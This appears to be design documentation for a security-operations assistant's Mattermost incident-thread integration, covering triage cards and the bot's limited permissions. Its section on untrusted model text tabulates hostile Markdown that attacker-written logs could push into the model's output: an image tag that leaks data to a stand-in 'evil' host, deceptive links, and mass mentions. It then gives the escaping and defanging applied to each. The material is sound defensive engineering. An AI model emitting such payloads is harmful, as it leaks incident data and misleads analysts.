# War room: the assistant in Mattermost

The analyst interface of [ADR 0005](adr/0005-chatops-war-room.md): one thread per incident in
`~soc-incidents`, where the assistant posts what it found and the team decides. It is a front end
of the response session ([response.md](response.md)): the rules (policy, two people, timeout,
audit) do not depend on it. Setting up Mattermost: [lab/README.md](../lab/README.md#the-war-room-mattermost).

## 1. The incident thread (`chat/`, `socassist chat post`)

```bash
uv run socassist chat check                                   # bot, channels, who the leads are
uv run socassist chat post -i INC-41270d33 -f tests/fixtures/wazuh
```

`chat post` starts the incident's response session (the triage runs once, as with
`socassist respond run`), opens its case, and posts the **triage card** as the root of a new
thread: severity, classification, hosts, window, ATT&CK, the summary, the injection warning,
the hypotheses, the proposed response with **who decides** each step (the policy's answer), the
guardrail notes, the model and the grounding count. An incident gets one thread
(`.data/chat-threads.json`); posting again gives its link. The audit log records the thread.

## 2. Model text is untrusted in chat too (`chat/cards.py`)

The model read attacker-written logs; whatever it writes may carry Markdown the attacker chose.
In a chat client that is more than cosmetics:

| Attack in the model's text | What it would do | What `safe()` does |
|---|---|---|
| `![x](https://evil/?q=…)` | the client fetches the image: data leaks in the URL | Markdown escaped, scheme and dots defanged |
| `[runbook](http://evil/…)` | a link that looks legitimate | escaped and defanged |
| `@channel`, `@alice`, `~soc-leads` | wakes everyone, or pings one person on the attacker's behalf | escaped, and a zero-width space breaks the mention (the server reads raw text) |
| a heading, a table, a quote, line breaks | imitates the bot's own card or a second post | escaped, and joined on one line |
| `evil.example`, `203.0.113.77` | clickable indicators | defanged: `evil[.]example`, `203[.]0[.]113[.]77` |

Only `chat/cards.py` writes Markdown; every model-written field goes through `safe()`, with a
length cap. Tested with hostile strings (`tests/test_chat.py`) and checked on the live server:
an escaped `@alice` left her mention count at 0, a raw one raised it to 1.

## 3. What the bot may do

The bot account belongs to the team and to `~soc-incidents` and `~soc-leads` (to read who the
leads are). It posts and edits its own messages; it creates no user and changes no setting. Its
token is `SOCA_CHAT_TOKEN` (the `MM_BOT_TOKEN` of `lab/mattermost/.env`), counted among the
deployment's secrets, so it is redacted if it ever shows up in model text.
